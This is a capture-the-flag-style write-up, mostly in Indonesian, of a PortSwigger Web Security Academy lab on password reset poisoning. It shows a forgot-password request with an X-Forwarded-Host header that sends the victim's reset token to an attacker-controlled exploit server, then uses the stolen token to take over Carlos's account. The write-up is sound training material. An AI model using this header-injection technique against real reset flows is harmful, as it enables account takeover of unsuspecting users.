# PortSwigger Web Security Academy

# Lab Write-up

## Password reset poisoning via middleware

* **Category:** Authentication Vulnerabilities → Vulnerabilities in other authentication mechanisms
* **Difficulty:** Apprentice
* **Status:** ✅ Solved

---

# Objective

* Memahami bagaimana password reset link dibuat oleh aplikasi.
* Menguji apakah aplikasi mempercayai header `X-Forwarded-Host`.
* Mengarahkan dynamically generated reset link ke attacker-controlled domain.
* Menangkap password reset token milik victim melalui exploit server.
* Menggunakan token tersebut untuk melakukan reset password dan login sebagai Carlos.

---

# Konsep

## Password Reset Poisoning

Password reset poisoning terjadi ketika aplikasi membuat password reset URL berdasarkan data yang dapat dikontrol attacker.

Normal:

```text
https://target.example/forgot-password?temp-forgot-password-token=TOKEN
```

Jika host dapat dipengaruhi attacker:

```text
https://attacker.example/forgot-password?temp-forgot-password-token=TOKEN
```

Ketika victim membuka link tersebut, reset token dapat terkirim ke server yang dikendalikan attacker.

Token kemudian dapat digunakan untuk melakukan password reset terhadap akun victim.

## Peran `X-Forwarded-Host`

`X-Forwarded-Host` umum digunakan oleh reverse proxy atau middleware untuk meneruskan informasi host kepada aplikasi backend.

Masalah keamanan muncul ketika aplikasi terlalu mempercayai header tersebut.

```text
Attacker
   |
   | POST /forgot-password
   | X-Forwarded-Host: attacker-domain
   v
Middleware / Reverse Proxy
   |
   v
Web Application
   |
   | Generate reset URL
   v
Victim receives reset email
   |
   | Opens poisoned link
   v
Attacker-controlled server
   |
   | Captures reset token
   v
Account Takeover
```

---

# Tools

* Burp Suite Professional
* Burp Repeater
* Browser
* PortSwigger Web Security Academy Exploit Server
* HTTP access log
* Interactsh (untuk memahami OAST/callback infrastructure)

---

# Langkah Penyelesaian

## 1. Investigasi Password Reset

Buka fitur **Forgot password**, masukkan username, dan amati email reset.

Email berisi link dengan parameter:

```text
temp-forgot-password-token
```

Contoh:

```text
https://target.example/forgot-password?temp-forgot-password-token=TOKEN
```

Token tersebut digunakan untuk mengakses halaman reset password.

## 2. Capture Request ke Burp Repeater

Request:

```http
POST /forgot-password HTTP/2
Host: TARGET.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=carlos
```

Kirim request ke **Burp Repeater**.

## 3. Identifikasi Header

Header yang relevan:

```http
X-Forwarded-Host
```

Header tersebut dapat memengaruhi dynamically generated reset link.

## 4. Siapkan Exploit Server

Buka **Exploit Server** dan catat URL yang diberikan PortSwigger.

Format:

```text
https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net
```

Exploit server digunakan sebagai attacker-controlled infrastructure untuk menerima request victim.

## 5. Poison Password Reset Request

Tambahkan:

```http
X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
```

Pastikan username:

```http
username=carlos
```

Contoh:

```http
POST /forgot-password HTTP/2
Host: TARGET.web-security-academy.net
X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
Content-Type: application/x-www-form-urlencoded

username=carlos
```

Kirim menggunakan **Burp Repeater**.

## 6. Capture Victim Reset Token

Lab kemudian mensimulasikan victim yang membuka poisoned reset link.

Exploit server menerima request seperti:

```text
GET /exploit/forgot-password?temp-forgot-password-token=TOKEN HTTP/1.1
User-Agent: Mozilla/5.0 (Victim)
```

Parameter penting:

```text
temp-forgot-password-token=TOKEN
```

Token tersebut merupakan reset token milik Carlos.

**Catatan:** response `404` pada access log tidak menjadi masalah. Yang penting request victim sudah mencapai exploit server dan token terlihat pada query parameter.

## 7. Gunakan Reset Link yang Valid

Kembali ke **Email Client** dan gunakan reset link yang valid menuju target, bukan poisoned link.

Struktur:

```text
https://TARGET.web-security-academy.net/forgot-password?temp-forgot-password-token=VALID_TOKEN
```

## 8. Ganti Token

Ganti nilai:

```text
temp-forgot-password-token
```

dengan token yang diperoleh dari access log exploit server.

Contoh:

```text
https://TARGET.web-security-academy.net/forgot-password?temp-forgot-password-token=STOLEN_TOKEN
```

Load URL tersebut.

## 9. Set Password Baru

Set password baru untuk akun Carlos.

```text
New password: <NEW-PASSWORD>
Confirm password: <NEW-PASSWORD>
```

## 10. Login sebagai Carlos

Login menggunakan:

```text
Username: carlos
Password: <NEW-PASSWORD>
```

Login berhasil dan lab menjadi:

```text
LAB Solved
```

---

# Evidence

Evidence utama:

1. `POST /forgot-password` berhasil dikirim melalui Burp Repeater.
2. Header `X-Forwarded-Host` berhasil digunakan.
3. Username diubah menjadi `carlos`.
4. Exploit server menerima request victim:

   ```text
   GET /exploit/forgot-password?temp-forgot-password-token=...
   ```
5. Reset token victim terlihat di access log.
6. Token digunakan pada reset link yang valid.
7. Password Carlos berhasil diubah.
8. Login sebagai Carlos berhasil.
9. Lab berstatus **Solved**.

---

# Hal yang Dipelajari

* Password reset poisoning
* HTTP header trust
* `X-Forwarded-Host`
* Reverse proxy / middleware
* Absolute URL generation
* Password reset token
* Token leakage
* Exploit Server
* OAST / out-of-band interaction
* Burp Repeater
* HTTP access log
* Account Takeover (ATO)
* Authentication mechanism vulnerabilities

---

# Kendala yang Ditemui

* Awalnya mencoba menggunakan Interactsh sebagai callback server.
* Interaction tidak langsung terlihat karena pada lab ini victim perlu mengakses poisoned reset URL.
* Setelah memahami alur lab, digunakan **PortSwigger Exploit Server** sesuai mekanisme lab.
* Access log menunjukkan request victim masuk ke exploit server meskipun response request adalah `404`.
* `404` tersebut bukan berarti exploit gagal; request dan token sudah berhasil diterima server.

---

# Insight

## 1. `X-Forwarded-Host` bukan otomatis vulnerability

Header ini sendiri bukan vulnerability.

Masalah terjadi ketika:

```text
Application
    ↓
Trusts attacker-controlled header
    ↓
Uses header for security-sensitive URL
```

Pertanyaan pentester yang penting:

> Apakah aplikasi mempercayai input yang seharusnya hanya berasal dari trusted infrastructure?

## 2. Middleware adalah security boundary

Arsitektur aplikasi modern dapat berupa:

```text
Internet
   ↓
CDN
   ↓
Load Balancer
   ↓
Reverse Proxy
   ↓
Application
```

Header seperti:

```text
Host
X-Forwarded-Host
X-Forwarded-Proto
X-Forwarded-For
```

dapat digunakan antar-layer.

Jika trust boundary tidak dikonfigurasi dengan benar, attacker dapat memengaruhi behavior backend.

## 3. Reset token adalah credential sementara

Reset token pada dasarnya berfungsi sebagai credential sementara:

```text
Password Reset Token
        ↓
Unauthorized Password Reset
        ↓
Account Access
```

Karena itu token leakage dapat berkembang menjadi **Account Takeover**.

## 4. Response code bukan satu-satunya indikator

Access log dapat menunjukkan:

```text
GET /exploit/forgot-password?temp-forgot-password-token=...
```

dengan status:

```text
404
```

Walaupun response `404`, request tetap mencapai exploit server.

Dalam penetration testing, jangan hanya melihat status code. Perhatikan juga:

```text
Request arrival
Headers
Query parameters
Logs
Timing
Out-of-band interactions
```

---

# Checklist

* [x] Investigate password reset functionality
* [x] Identify reset token
* [x] Capture `POST /forgot-password`
* [x] Send request to Burp Repeater
* [x] Identify `X-Forwarded-Host`
* [x] Obtain exploit server URL
* [x] Add `X-Forwarded-Host`
* [x] Change username to `carlos`
* [x] Send poisoned request
* [x] Observe victim request in exploit server log
* [x] Capture victim reset token
* [x] Use valid reset URL
* [x] Replace token with stolen token
* [x] Set new password
* [x] Login as Carlos
* [x] Lab Solved

---

# Result

**✅ Lab Successfully Solved**

### Vulnerability

```text
Password Reset Poisoning via Middleware
```

### Root Cause

```text
Application trusts attacker-controlled
X-Forwarded-Host header when generating
password reset URLs.
```

### Impact

```text
Password Reset Token Exposure
        ↓
Unauthorized Password Reset
        ↓
Potential Account Takeover (ATO)
```

---

# Key Takeaway

> **Never assume that a security-sensitive URL is safe merely because it is generated server-side. Determine which request values influence its construction and whether those values originate from a trusted source.**

Lab ini melatih methodology:

```text
Observe
   ↓
Identify Trust Boundary
   ↓
Manipulate Input
   ↓
Observe Out-of-Band Behavior
   ↓
Capture Token
   ↓
Demonstrate Impact
```
